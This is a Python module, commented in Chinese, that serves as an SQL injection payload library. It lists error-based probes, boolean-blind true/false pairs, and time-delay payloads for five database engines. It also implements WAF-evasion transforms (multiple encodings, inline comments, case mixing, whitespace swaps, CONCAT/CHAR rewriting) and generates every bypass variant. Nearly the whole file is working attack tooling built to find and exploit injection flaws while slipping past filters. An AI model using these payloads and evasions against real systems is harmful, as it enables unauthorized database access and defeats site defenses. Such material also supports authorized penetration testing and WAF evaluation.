"""payloads.py - SQL 注入探测 payload 与 WAF 绕过变体

每个 payload 是一个字典：{name, prefix, suffix, type}
  type: "error" (报错型) / "bool" (布尔盲注) / "time" (时间盲注)
prefix/suffix 用于包裹原始参数值，构成完整注入字符串。
"""
from __future__ import annotations

from typing import List, Dict

# ---------------------------------------------------------------------------
# 基础探测 payload（报错型，快速判断注入点）
# ---------------------------------------------------------------------------
ERROR_PAYLOADS: List[Dict] = [
    {"name": "quote-break",     "value": "'",                 "type": "error"},
    {"name": "double-quote",    "value": '"',                 "type": "error"},
    {"name": "quote-paren",     "value": "')",                "type": "error"},
    {"name": "double-paren",    "value": '")',                "type": "error"},
    {"name": "backslash",       "value": "\\",                "type": "error"},
    {"name": "or-1eq1",         "value": "' OR '1'='1",       "type": "error"},
    {"name": "or-1eq1-comment", "value": "' OR 1=1-- -",      "type": "error"},
    {"name": "and-1eq2",        "value": "' AND '1'='2",      "type": "error"},
    {"name": "union-null",      "value": "' UNION SELECT NULL-- -", "type": "error"},
]

# ---------------------------------------------------------------------------
# 布尔盲注探测（TRUE / FALSE 成对）
# ---------------------------------------------------------------------------
BOOL_PAIRS: List[Dict] = [
    {
        "name": "and-true-false",
        "true":  "' AND '1'='1",
        "false": "' AND '1'='2",
    },
    {
        "name": "or-true-false",
        "true":  "' OR '1'='1",
        "false": "' OR '1'='2",
    },
    {
        "name": "numeric-and",
        "true":  "1 AND 1=1",
        "false": "1 AND 1=2",
    },
    {
        "name": "numeric-subtract",
        "true":  "1-0",
        "false": "1-1",
    },
]

# ---------------------------------------------------------------------------
# 时间盲注探测（不同 DBMS 的延时函数）
# ---------------------------------------------------------------------------
TIME_PAYLOADS: List[Dict] = [
    {"name": "mysql-sleep",    "value": "' AND SLEEP(5)-- -",              "dbms": "mysql"},
    {"name": "mysql-benchmark","value": "' AND BENCHMARK(5000000,MD5(1))-- -", "dbms": "mysql"},
    {"name": "pg-sleep",       "value": "'; SELECT pg_sleep(5)-- -",       "dbms": "postgresql"},
    {"name": "mssql-waitfor",  "value": "'; WAITFOR DELAY '0:0:5'-- -",    "dbms": "mssql"},
    {"name": "oracle-dbms",    "value": "'||DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -", "dbms": "oracle"},
    {"name": "sqlite-randomblob","value": "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000))))-- -", "dbms": "sqlite"},
    {"name": "stacked-sleep",  "value": "';SELECT SLEEP(5)#",              "dbms": "mysql"},
]

# ---------------------------------------------------------------------------
# WAF 绕过变体（编码 / 注释 / 等价替换）
# ---------------------------------------------------------------------------
WAF_BYPASS_TRANSFORMS: List[Dict] = [
    {
        "name": "url-encode",
        "desc": "URL 编码关键字符（空格->%20，单引号->%27）",
        "transform": "urlencode",
    },
    {
        "name": "double-url-encode",
        "desc": "双重 URL 编码",
        "transform": "double_urlencode",
    },
    {
        "name": "hex-encode",
        "desc": "字符串十六进制编码（MySQL 0x...）",
        "transform": "hex",
    },
    {
        "name": "comment-inline",
        "desc": "关键字内插注释（SEL/**/ECT）",
        "transform": "inline_comment",
    },
    {
        "name": "case-mix",
        "desc": "大小写混合（sElEcT）",
        "transform": "case_mix",
    },
    {
        "name": "whitespace-alt",
        "desc": "空白替换（空格->%09/%0a/**/）",
        "transform": "whitespace_alt",
    },
    {
        "name": "concat-bypass",
        "desc": "CONCAT/CHAR 拼接绕过关键字过滤",
        "transform": "concat",
    },
]


def _urlencode(s: str) -> str:
    from urllib.parse import quote
    return quote(s, safe="")


def _hex_encode(s: str) -> str:
    return "0x" + s.encode("utf-8").hex()


def _inline_comment(s: str) -> str:
    """在关键字中间插入注释，如 SELECT -> SEL/**/ECT。"""
    for kw in ("SELECT", "UNION", "FROM", "WHERE", "AND", "OR", "SLEEP", "BENCHMARK"):
        if kw in s:
            mid = len(kw) // 2
            s = s.replace(kw, kw[:mid] + "/**/" + kw[mid:], 1)
    return s


def _case_mix(s: str) -> str:
    out = []
    for i, ch in enumerate(s):
        if ch.isalpha():
            out.append(ch.upper() if i % 2 == 0 else ch.lower())
        else:
            out.append(ch)
    return "".join(out)


def _whitespace_alt(s: str) -> str:
    import itertools
    # 轮流用不同空白替代
    alts = itertools.cycle(["%09", "%0a", "/**/", "+"])
    out = []
    for ch in s:
        if ch == " ":
            out.append(next(alts))
        else:
            out.append(ch)
    return "".join(out)


def _concat(s: str) -> str:
    """把单引号字符串转为 CONCAT(CHAR(...)) 形式（MySQL）。"""
    import re
    def repl(m):
        inner = m.group(1)
        chars = ",".join(str(ord(c)) for c in inner)
        return f"CONCAT(CHAR({chars}))"
    return re.sub(r"'([^']*)'", repl, s)


TRANSFORM_FUNCS = {
    "urlencode": _urlencode,
    "double_urlencode": lambda s: _urlencode(_urlencode(s)),
    "hex": _hex_encode,
    "inline_comment": _inline_comment,
    "case_mix": _case_mix,
    "whitespace_alt": _whitespace_alt,
    "concat": _concat,
}


def apply_transform(value: str, transform: str) -> str:
    """对 payload 应用指定绕过变换。"""
    fn = TRANSFORM_FUNCS.get(transform)
    return fn(value) if fn else value


def build_payloads() -> List[Dict]:
    """生成完整 payload 列表（含所有 WAF 绕过变体）。"""
    result: List[Dict] = []

    for p in ERROR_PAYLOADS:
        result.append(p)
        # 每个报错 payload 也生成绕过变体
        for t in WAF_BYPASS_TRANSFORMS:
            result.append({
                "name": f"{p['name']}-{t['name']}",
                "value": apply_transform(p["value"], t["transform"]),
                "type": p["type"],
                "bypass": t["name"],
            })

    for pair in BOOL_PAIRS:
        result.append(pair)

    for p in TIME_PAYLOADS:
        result.append(p)

    return result


if __name__ == "__main__":
    pl = build_payloads()
    print(f"共 {len(pl)} 条 payload")
    for p in pl[:10]:
        print(p)
